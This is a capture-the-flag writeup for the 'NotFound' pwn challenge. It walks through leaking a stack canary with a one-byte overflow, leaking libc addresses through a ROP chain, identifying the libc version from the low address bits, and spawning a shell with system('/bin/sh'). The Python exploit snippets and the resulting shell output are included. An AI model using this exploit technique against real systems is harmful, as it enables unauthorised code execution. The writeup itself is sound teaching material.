---
title: "ret2libc without libc | BSides Algiers 2k26 NotFound writeup"
summary: "A ret2libc challenge with no libc provided. I leak the canary with a one-byte overflow, identify the libc version from the low 12 bits of function addresses, and call system(\"/bin/sh\")."
comment: "Even without the libc, the low 12 bits tell you which version it is. Filling in what's missing by inference is a good instinct to have."
---

A writeup for "NotFound", a pwn challenge from BSides Algiers 2k26 CTF. No libc is provided, so the main task is to identify the version from the last 3 hex digits of leaked addresses.

> I just started learning pwn. They said this one is easy, but we lost libc.
> I don't know what to do. Can you help me?

- Target: `nc pwn-notfound.challenges.bsides.shellmates.club 11407`
- Files: only `chall` (x86-64 ELF, no PIE) and `main.c`. **No libc is provided**
- Tags: pwn, rop, ret2libc, libc-database
- Flag: `shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}`

## First look

```c
void gadgets() {
    __asm__("pop %rdi; ret");          // a gadget for setting the first argument is provided
}

void vuln() {
    char buf[40];
    printf("Name: ");
    read(0, buf, 41);                  // (1) overflows by just 1 byte
    printf("Hello, %s\n", buf);
    puts("We lost our library. Can you find it?");
    printf("> ");
    read(0, buf, 0x200);               // (2) overflows by a lot
    puts("Not found.");
}
```

What the disassembly tells us:

```plain
401291: movq %fs:0x28, %rax        ← stack canary present
40129a: movq %rax, -0x8(%rbp)      ← canary is at rbp-8
4012b4: leaq -0x30(%rbp), %rax     ← buf is at rbp-0x30
4011d1: popq %rdi ; retq           ← pop rdi; ret
```

- Right after `buf` (40 bytes) comes the canary, then the saved rbp, then the return address.
- PLT: `puts` = `0x401080`. GOT: `puts` = `0x404018`, `printf` = `0x404028`, `read` = `0x404030`, `setvbuf` = `0x404038`.

## The bugs

1. The first `read` takes 41 bytes. The 41st byte lands on **the lowest byte of the canary**. That byte is always 0 (so it acts as a string terminator). If we overwrite it with a non-zero byte, `printf("%s")` does not stop and also prints the remaining 7 bytes of the canary.
2. The second `read` takes 0x200 bytes. If we write the canary back with the correct value, we control everything from the return address onward.

## Exploitation

### 1. Leak the canary

Send `A` × 41. In the reply `Hello, AAAA…`, the 7 bytes after the 41 characters are the upper 7 bytes of the canary. After them comes the saved rbp.

```python
s.sendall(b"A" * 41)
out = ru(s, b"> ")
i = out.index(b"A" * 41) + 41
rest = out[i:out.index(b"\nWe lost")]
canary = b"\x00" + rest[:7]
rbp = rest[7:].ljust(8, b"\x00")[:8]
```

### 2. Leak libc addresses and return to `vuln`

Calling `puts(GOT address)` prints the libc function address stored in the GOT as a string.

```python
chain = b""
for n in ("puts", "printf", "read", "setvbuf", "__libc_start_main"):
    chain += p64(POP_RDI) + p64(GOT[n]) + p64(PUTS_PLT)
payload = b"B" * 40 + p64(canary) + p64(rbp) + chain + p64(VULN)
```

```plain
puts              0x7f0983adada0
printf            0x7f0983aba680
read              0x7f0983b6e8a0
setvbuf           0x7f0983adb540
__libc_start_main 0x7f0983a83dc0
```

### 3. Identify the libc version

The addresses change every run. But libc is mapped on page (0x1000) boundaries, so **the low 12 bits stay the same**. The combination of these "last 3 digits" identifies the version. I sent them to a public libc database (libc.rip).

```plain
$ curl -X POST https://libc.rip/api/find -H 'Content-Type: application/json' \
    -d '{"symbols":{"puts":"da0","printf":"680","read":"8a0","setvbuf":"540","__libc_start_main":"dc0"}}'
```

It narrowed down to a single match: **`libc6_2.35-0ubuntu3.18_amd64`**.

| Symbol | Offset |
| --- | --- |
| `puts` | 0x80da0 |
| `system` | 0x50d00 |
| `"/bin/sh"` | 0x1d8678 |

The flag text (last nibbles = found by the low digits) refers to this step.

### 4. `system("/bin/sh")`

On the second pass through `vuln`, overflow again. The canary does not change within the same process.

```python
base = puts - 0x80da0
payload = b"D" * 40 + p64(canary) + p64(rbp) \
        + p64(RET) + p64(POP_RDI) + p64(base + 0x1d8678) + p64(base + 0x50d00)
```

The leading `ret` (`0x4011d2`) aligns the stack to 16 bytes. The `movaps` inside `system` crashes if `rsp` is not a multiple of 16.

How to count: call the return address slot number 0. The function address must land on an **odd-numbered** slot. With `ret`(0) `pop rdi`(1) `"/bin/sh"`(2) `system`(3), it is slot 3.

## Result

```plain
canary 0x964f502c8965c800 puts 0x7f0cdb1edda0 libc base 0x7f0cdb16d000
Not found.
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
-r--r--r-- 1 root ctf     52 Dec 14 22:55 flag.txt
shellmates{m1r4g3_l1bc_sp0tt3d_by_1ts_l4st_n1bbl3s}
```

## Pitfalls

- If the upper 7 bytes of the canary happen to contain a 0, `%s` stops there and you cannot get all 7 bytes (about a 7/256 chance). I hit this once. Reconnecting fixes it.
- After computing the libc base, always check that the low 12 bits are 0 (`assert base & 0xfff == 0`). If not, the version is wrong.

## Takeaways

- Even without the libc file, leaking 2–3 function addresses lets you identify the version from the low 12 bits.
- Leaking only one leaves many candidates. Sending five gave a single match.
